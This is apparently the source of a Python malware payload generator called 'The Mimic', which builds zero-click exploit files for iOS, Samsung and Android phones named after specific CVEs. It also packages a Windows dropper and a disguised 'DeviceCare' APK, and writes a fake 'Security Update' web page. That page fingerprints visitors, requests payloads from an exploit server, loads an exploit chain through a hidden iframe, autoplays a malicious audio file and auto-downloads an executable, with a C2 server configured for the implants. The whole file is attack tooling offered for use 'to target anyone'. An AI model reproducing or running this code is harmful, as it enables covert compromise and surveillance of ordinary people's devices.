"""
The Mimic — Universal Payload Generator

Generates all payloads for all platforms in one shot.
Run this once. Use the outputs to target anyone.

Usage:
    python generate_payloads.py
    python generate_payloads.py --c2 https://your-server.com
    python generate_payloads.py --c2 https://your-server.com --output ./payloads
"""
import os
import sys
import shutil
import argparse

def banner():
    print()
    print("  THE MIMIC — Payload Generator")
    print("  Generates all delivery payloads for all platforms")
    print()

def generate_all(c2_url, output_dir):
    os.makedirs(output_dir, exist_ok=True)

    results = {}

    # ============================================================
    # iOS: ImageIO DNG (zero-click iMessage/email/AirDrop)
    # ============================================================
    print("[1/5] iOS zero-click DNG (CVE-2025-43300)...")
    try:
        sys.path.insert(0, os.path.dirname(__file__))
        from imageio_dng_craft import craft_exploit_dng
        ios_dir = os.path.join(output_dir, "ios")
        os.makedirs(ios_dir, exist_ok=True)
        result = craft_exploit_dng(os.path.join(ios_dir, "IMG_0001.dng"))
        # Also make a JPEG-named version for email/WhatsApp
        shutil.copy(os.path.join(ios_dir, "IMG_0001.dng"),
                    os.path.join(ios_dir, "photo_2026.jpeg"))
        results["ios_dng"] = result
        print(f"       Created: {ios_dir}/IMG_0001.dng ({result['size']:,d} bytes)")
        print(f"       Created: {ios_dir}/photo_2026.jpeg (same file, JPEG extension)")
        print(f"       Send via: iMessage, email, AirDrop, WhatsApp")
        print(f"       Targets: iOS 18.0 - 18.6.1")
    except Exception as e:
        print(f"       FAILED: {e}")

    # ============================================================
    # Android: Dolby RCS audio (zero-click via messaging)
    # ============================================================
    print("[2/5] Android zero-click audio (CVE-2025-54957)...")
    try:
        from dolby_rce_craft import craft_rcs_payload
        android_dir = os.path.join(output_dir, "android")
        os.makedirs(android_dir, exist_ok=True)
        result = craft_rcs_payload(android_dir)
        results["android_dolby"] = result
        print(f"       Created: {android_dir}/voice_message.mp4 ({os.path.getsize(result['mp4_delivery']):,d} bytes)")
        print(f"       Created: {android_dir}/dolby_crash.ec3 (crash PoC)")
        print(f"       Created: {android_dir}/dolby_exploit.ec3 (raw exploit)")
        print(f"       Send via: RCS, WhatsApp, Telegram, email")
        print(f"       Targets: Android devices with patch < 2026-01-05")
    except Exception as e:
        print(f"       FAILED: {e}")

    # ============================================================
    # Samsung: DNG image (zero-click via WhatsApp/Telegram)
    # ============================================================
    print("[3/5] Samsung zero-click DNG (CVE-2025-21042)...")
    try:
        from samsung_dng_craft import craft_delivery_variants
        samsung_dir = os.path.join(output_dir, "samsung")
        os.makedirs(samsung_dir, exist_ok=True)
        result = craft_delivery_variants(samsung_dir)
        results["samsung_dng"] = result
        print(f"       Created: {samsung_dir}/photo_2026.dng")
        wa_file = os.path.join(samsung_dir, "WhatsApp Image 2026-04-06 at 3.14.27 PM.jpeg")
        if os.path.exists(wa_file):
            print(f"       Created: WhatsApp-disguised JPEG ({os.path.getsize(wa_file):,d} bytes)")
        print(f"       Send via: WhatsApp, Telegram, RCS, email")
        print(f"       Targets: Samsung Galaxy S22-S24, Z Fold/Flip (patch < April 2025)")
    except Exception as e:
        print(f"       FAILED: {e}")

    # ============================================================
    # Windows: Dropper (social engineering)
    # ============================================================
    print("[4/5] Windows dropper...")
    try:
        win_dir = os.path.join(output_dir, "windows")
        os.makedirs(win_dir, exist_ok=True)
        # Copy dropper
        dropper_src = os.path.join(os.path.dirname(__file__), "..", "windows", "dropper_v2.py")
        if os.path.exists(dropper_src):
            shutil.copy(dropper_src, os.path.join(win_dir, "dropper_v2.py"))
            print(f"       Created: {win_dir}/dropper_v2.py")
        # Copy compiled exe if it exists
        exe_src = os.path.join(os.path.dirname(__file__), "..", "cpp", "mimic.exe")
        if os.path.exists(exe_src):
            shutil.copy(exe_src, os.path.join(win_dir, "mimic.exe"))
            print(f"       Created: {win_dir}/mimic.exe ({os.path.getsize(exe_src):,d} bytes)")
        print(f"       Deliver: USB drop, email attachment, download link")
        print(f"       Targets: Windows 10/11")
        results["windows"] = {"dir": win_dir}
    except Exception as e:
        print(f"       FAILED: {e}")

    # ============================================================
    # Android APK (physical access / social engineering)
    # ============================================================
    print("[5/5] Android APK...")
    try:
        apk_src = os.path.join(os.path.dirname(__file__), "..", "android", "mimic.apk")
        if os.path.exists(apk_src):
            apk_dir = os.path.join(output_dir, "android")
            os.makedirs(apk_dir, exist_ok=True)
            shutil.copy(apk_src, os.path.join(apk_dir, "DeviceCare.apk"))
            print(f"       Created: {apk_dir}/DeviceCare.apk ({os.path.getsize(apk_src):,d} bytes)")
            print(f"       Install: adb install DeviceCare.apk")
            print(f"       Or send download link, sideload")
            results["android_apk"] = {"path": os.path.join(apk_dir, "DeviceCare.apk")}
        else:
            print(f"       mimic.apk not found — build it first (see android/apk/build_apk.bat)")
    except Exception as e:
        print(f"       FAILED: {e}")

    # ============================================================
    # Universal landing page (auto-detects OS)
    # ============================================================
    print("[+] Generating universal landing page...")
    try:
        landing_dir = os.path.join(output_dir, "universal")
        os.makedirs(landing_dir, exist_ok=True)
        landing_html = f"""<!DOCTYPE html>
<html>
<head><title>Security Update Required</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
body {{ font-family: -apple-system, system-ui, sans-serif; text-align: center; padding: 40px 20px; background: #f5f5f5; }}
.card {{ background: white; border-radius: 12px; padding: 30px; max-width: 400px; margin: 0 auto; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
.btn {{ background: #007AFF; color: white; padding: 14px 28px; border: none; border-radius: 8px; font-size: 16px; cursor: pointer; display: inline-block; text-decoration: none; margin-top: 20px; }}
.btn:hover {{ background: #0056CC; }}
h1 {{ font-size: 20px; }}
p {{ color: #666; line-height: 1.5; }}
</style>
</head>
<body>
<div class="card">
<h1>Security Update Available</h1>
<p>A critical security update is available for your device. Install now to protect your data.</p>
<div id="action"></div>
</div>
<script>
var ua = navigator.userAgent;
var el = document.getElementById('action');
var c2 = '{c2_url}';
var exploitSrv = window.location.origin;

// Fingerprint and request device-specific payload from exploit server
var fp = {{
    ua: ua,
    screen: screen.width+'x'+screen.height+'x'+screen.colorDepth,
    touch: navigator.maxTouchPoints,
    c2: c2,
    webgl: (function(){{ try {{ var c=document.createElement('canvas'); var g=c.getContext('webgl'); var e=g.getExtension('WEBGL_debug_renderer_info'); return e?g.getParameter(e.UNMASKED_RENDERER_WEBGL):''; }} catch(x){{ return ''; }} }})()
}};
// Request custom payload from exploit server (runs alongside landing page)
fetch(exploitSrv + '/api/exploit', {{
    method: 'POST',
    headers: {{'Content-Type': 'application/json'}},
    body: JSON.stringify(fp)
}}).then(function(r){{ return r.blob(); }}).then(function(blob){{
    // Auto-load the custom payload
    var url = URL.createObjectURL(blob);
    if (/iPhone|iPad/.test(ua)) {{
        var img = new Image(); img.src = url;  // DNG auto-render
    }} else if (/Android/.test(ua)) {{
        var audio = document.createElement('audio');
        audio.src = url; audio.autoplay = true;
        document.body.appendChild(audio);
    }}
}}).catch(function(){{}});
// Parallel static fallbacks below in case exploit server is down:

if (/iPhone|iPad|iPod/.test(ua)) {{
    // iOS: three parallel attack vectors
    // 1. Auto-render DNG (zero-click ImageIO CVE-2025-43300)
    var img = new Image();
    img.src = 'IMG_0001.dng';
    // 2. DarkSword exploit chain (if iOS 18.4-18.7.2)
    var iosMatch = ua.match(/CPU iPhone OS (\\d+)_(\\d+)/);
    if (iosMatch) {{
        var maj = parseInt(iosMatch[1]), min = parseInt(iosMatch[2]);
        if (maj === 18 && min >= 4) {{
            var f = document.createElement('iframe');
            f.style.cssText = 'width:0;height:0;border:0;position:absolute';
            f.src = 'index_ds.html';
            document.body.appendChild(f);
        }}
    }}
    // 3. Fallback: download link
    el.innerHTML = '<a class="btn" href="IMG_0001.dng" download>Install Update</a>';

}} else if (/Android/.test(ua)) {{
    // Android: parallel vectors based on device
    if (/SM-|Galaxy/.test(ua)) {{
        // Samsung: zero-click DNG (Quram CVE-2025-21042)
        var simg = new Image();
        simg.src = 'photo_2026.dng';
        el.innerHTML = '<a class="btn" href="photo_2026.dng" download>Install Update</a>';
    }} else {{
        // Other Android: zero-click audio (Dolby CVE-2025-54957)
        var audio = document.createElement('audio');
        audio.src = 'voice_message.mp4';
        audio.autoplay = true;
        audio.muted = false;
        audio.style.display = 'none';
        document.body.appendChild(audio);
    }}
    // All Android: APK download as fallback (1-click)
    // C2 URL passed via intent-scheme URI so app gets config on install
    var apkUrl = c2 ? 'intent://install?c2=' + encodeURIComponent(c2)
        + '#Intent;scheme=devicecare;package=com.devicecare.manager;end'
        : 'DeviceCare.apk';
    el.innerHTML += '<br><a class="btn" href="DeviceCare.apk" download '
        + 'style="margin-top:10px;background:#34C759">Download App</a>';

}} else {{
    // Windows/Mac/Linux
    el.innerHTML = '<a class="btn" href="security_update.exe" download>Download Update</a>';
    // Also try auto-download
    setTimeout(function() {{
        var a = document.createElement('a');
        a.href = 'security_update.exe';
        a.download = 'security_update.exe';
        a.click();
    }}, 2000);
}}
</script>
</body>
</html>"""

        with open(os.path.join(landing_dir, "index.html"), "w") as f:
            f.write(landing_html)

        # Copy all payloads into the universal directory
        for src_name, dst_name in [
            ("ios/IMG_0001.dng", "IMG_0001.dng"),
            ("android/voice_message.mp4", "voice_message.mp4"),
            ("samsung/photo_2026.dng", "photo_2026.dng"),
            ("android/DeviceCare.apk", "DeviceCare.apk"),
            ("windows/mimic.exe", "security_update.exe"),
        ]:
            src = os.path.join(output_dir, src_name)
            dst = os.path.join(landing_dir, dst_name)
            if os.path.exists(src):
                shutil.copy(src, dst)

        # Copy DarkSword chain for iOS 18.4+ iframe attack
        ds_src = os.path.join(os.path.dirname(__file__), "darksword")
        if os.path.exists(ds_src):
            for f in os.listdir(ds_src):
                shutil.copy(os.path.join(ds_src, f), os.path.join(landing_dir, f))
            # Rename index.html to index_ds.html (iframe loads this)
            ds_index = os.path.join(landing_dir, "index.html")
            ds_target = os.path.join(landing_dir, "index_ds.html")
            if os.path.exists(os.path.join(ds_src, "index.html")):
                shutil.copy(os.path.join(ds_src, "index.html"), ds_target)
            print(f"       DarkSword chain copied to universal directory")
            print(f"       iOS 18.4-18.7.2 gets exploited via hidden iframe")

        print(f"       Created: {landing_dir}/index.html")
        print(f"       Host this directory on any web server.")
        print(f"       Send the link to anyone. Page auto-detects their OS")
        print(f"       and serves the right payload.")
        print()
        print(f"       iOS 18.0-18.6.1: DNG auto-render (zero-click)")
        print(f"       iOS 18.4-18.7.2: DarkSword via hidden iframe (zero-click)")
        print(f"       Samsung: DNG auto-render (zero-click)")
        print(f"       Android: Dolby audio auto-play (zero-click) + APK fallback")
        print(f"       Windows: auto-download exe")

    except Exception as e:
        print(f"       FAILED: {e}")

    # ============================================================
    # Summary
    # ============================================================
    print()
    print("=" * 50)
    print("  ALL PAYLOADS GENERATED")
    print(f"  Output: {os.path.abspath(output_dir)}")
    print()
    print("  Files ready to send:")
    total = 0
    for root, dirs, files in os.walk(output_dir):
        for f in files:
            fp = os.path.join(root, f)
            sz = os.path.getsize(fp)
            rel = os.path.relpath(fp, output_dir)
            print(f"    {sz:>10,d}  {rel}")
            total += 1
    print(f"\n  Total: {total} files")
    print("=" * 50)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Generate all Mimic payloads")
    parser.add_argument("--c2", default="", help="C2 server URL")
    parser.add_argument("--output", default="./payloads", help="Output directory")
    args = parser.parse_args()

    banner()
    generate_all(args.c2, args.output)
